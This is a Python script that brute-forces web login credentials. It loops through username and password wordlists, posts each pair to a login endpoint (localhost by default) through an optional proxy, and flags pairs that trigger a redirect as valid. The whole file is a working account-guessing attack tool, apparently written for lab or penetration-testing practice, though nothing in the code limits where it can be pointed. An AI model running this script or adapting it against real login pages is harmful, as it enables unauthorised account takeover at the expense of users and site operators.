import argparse
import re
from pathlib import Path

import requests

BASE_DIR = Path(__file__).resolve().parent
DEFAULT_USERS = BASE_DIR / "users.txt"
DEFAULT_PASSWORDS = BASE_DIR / "passwords.txt"


def build_parser():
    parser = argparse.ArgumentParser(
        description="Full credential brute force using username/password wordlists."
    )
    parser.add_argument("--url", default="http://localhost/login.php", help="Target login endpoint.")
    parser.add_argument("--users", default=str(DEFAULT_USERS), help="Path to usernames list.")
    parser.add_argument("--passwords", default=str(DEFAULT_PASSWORDS), help="Path to passwords list.")
    parser.add_argument(
        "--proxy",
        default="http://127.0.0.1:8080",
        help="HTTP proxy. Use 'none' to disable.",
    )
    parser.add_argument("--timeout", type=float, default=10.0, help="Request timeout in seconds.")
    return parser


def load_wordlist(path):
    with open(path, "r", encoding="utf-8") as handle:
        return [line.strip() for line in handle if line.strip()]


def login_brute_force(url, users, passwords, proxy, timeout):
    proxies = {"http": proxy, "https": proxy} if proxy.lower() != "none" else None

    for user in users:
        for password in passwords:
            payload = {"username": user, "password": password}
            try:
                response = requests.post(url, data=payload, proxies=proxies, timeout=timeout)
            except requests.RequestException as exc:
                print(f"[!] Error for {user}:{password} -> {exc}")
                continue

            if re.search(r"Invalid", response.text, re.IGNORECASE):
                print(f"Invalid: {user}:{password}")
                continue

            for step in response.history:
                if step.status_code in (301, 302, 303, 307, 308):
                    loc = step.headers.get("Location", "")
                    print(f"Valid -> Redirect to -> {loc}: {user}:{password}")
                    break
            else:
                print(f"Unable to determine login status for {user}:{password}")


def main():
    args = build_parser().parse_args()
    users = load_wordlist(args.users)
    passwords = load_wordlist(args.passwords)
    login_brute_force(args.url, users, passwords, args.proxy, args.timeout)


if __name__ == "__main__":
    main()
